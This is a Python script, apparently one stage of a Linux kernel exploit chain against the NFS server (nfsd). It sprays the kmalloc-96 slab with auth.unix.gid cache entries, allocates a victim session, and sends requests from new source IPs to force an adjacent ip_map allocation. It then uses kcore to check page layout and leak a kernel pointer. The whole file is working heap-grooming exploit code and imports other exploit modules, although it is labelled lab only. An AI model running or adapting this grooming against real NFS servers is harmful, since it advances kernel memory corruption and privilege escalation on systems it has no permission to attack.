#!/usr/bin/env python3
"""IP1: can a fresh kmalloc-96 ip_map page be placed at X+1?

Saturate kmalloc-96 with auth.unix.gid entries (one per uid, no DRC cost),
create a 42-slot session (fresh k96 page X), then make the kernel allocate a
NEW ip_map entry (first AUTH_UNIX request from a new source IP).  Same cache,
so the new slab page should follow X.  kcore verifies and prints m_client
(the kmalloc-64 unix_domain address) if the entry is at X+1.

LAB ONLY (uses kcore).
"""
import os
import socket
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
SRC = os.environ.get("IP1_SRC", "10.0.3.77")
NUIDS = int(os.environ.get("IP1_UIDS", "900"))
NIPS = int(os.environ.get("IP1_IPS", "1"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
os.environ["SAC"] = "0"
os.environ["GUARD"] = "0"
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import tf2_chain as TC     # noqa: E402

K = T.KCX


def saturate_uids(ch, n):
    """One unix_gid cache entry (kmalloc-96) per distinct uid, no session."""
    ok = 0
    for i in range(n):
        uid = 30000 + i
        op = (Z.p32(Z.OP_EXCHANGE_ID) + Z.p64(int.from_bytes(os.urandom(8), "big"))
              + Z.opaque(b"s%d" % uid) + Z.p32(0) + Z.p32(0) + Z.p32(0))
        try:
            st, _b, _f = ch.cn.call([op], cred=Z.cred_unix(uid, uid, ()),
                                    label="sat")
            ok += (st == Z.E_OK)
        except Exception:                            # noqa: BLE001
            break
    return ok


def new_ip_request(src, tag=b"ipx"):
    s = socket.create_connection((HOST, PORT), timeout=10,
                                 source_address=(src, 0))
    s.settimeout(15)
    body = Z.compound(tag, [Z.p32(Z.OP_EXCHANGE_ID)
                            + Z.p64(int.from_bytes(os.urandom(8), "big"))
                            + Z.opaque(b"ip1-" + src.encode())
                            + Z.p32(0) + Z.p32(0) + Z.p32(0)])
    cred = Z.cred_unix(0, 0, ())
    msg = Z.rpc_msg(0x70000001, body, cred)
    s.sendall(Z.p32(0x80000000 | len(msg)) + msg)
    try:
        s.recv(65536)
    except OSError:
        pass
    s.close()


def dump_page(pg, label):
    cls = "?"
    try:
        p = K.page(pg)
        cls = ("free/pt" if (not p or (p["inuse"] == 0 and p["objects"] == 0))
               else "objs=%d" % p["objects"])
    except Exception:                                # noqa: BLE001
        pass
    try:
        mem = K.read(pg, 0x1000)
    except Exception:                                # noqa: BLE001
        print("[ip1] %s %#x %s unreadable" % (label, pg, cls), flush=True)
        return
    hits = []
    for off in range(0, 0x1000 - 0x60, 0x60):
        if mem[off + 0x30:off + 0x38] == b"nfsd\x00\x00\x00\x00":
            mc = struct.unpack_from("<Q", mem, off + 0x48)[0]
            hits.append((off, hex(mc)))
    canon = sum(1 for i in range(0, 0xFF8, 8)
                if 0xFFFF800000000000 <= struct.unpack_from("<Q", mem, i)[0]
                < 0xFFFFFF0000000000)
    print("[ip1] %s %#x cls=%s canon=%d ip_maps=%d %s" %
          (label, pg, cls, canon, len(hits), hits[:4]), flush=True)


def main():
    ch = T._new_chain()
    ch.fill96(why="ip1")
    print("[ip1] slab96 pre: %r" % (TC.slabinfo().get("kmalloc-96"),),
          flush=True)
    made = saturate_uids(ch, NUIDS)
    print("[ip1] uids saturated %d slab96: %r" %
          (made, TC.slabinfo().get("kmalloc-96")), flush=True)
    sid, cached, reqs = ch.cn.create_session(T.Z.MAXRESP_CACHED, 42, "ip1vic")
    print("[ip1] victim sid=%s cached=%d reqs=%d" %
          (sid.hex()[:12], cached, reqs), flush=True)
    sl = K.sess(sid)
    print("[ip1] session %s" % ("None" if sl is None else hex(sl)), flush=True)
    X = None
    if sl:
        X = K.q(sl + 176) & ~0xFFF
        print("[ip1] X=%#x slot0=%#x" % (X, K.q(sl + 176)), flush=True)
        dump_page(X + 0x1000, "X+1 pre ")
    for k in range(NIPS):
        ip = SRC if k == 0 else SRC.rsplit(".", 1)[0] + ".%d" % (
            int(SRC.rsplit(".", 1)[1]) + k)
        new_ip_request(ip)
        print("[ip1] new-ip request from %s" % ip, flush=True)
        if X is not None:
            dump_page(X + 0x1000, "X+1 post")
            dump_page(X - 0x1000, "X-1 post")
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
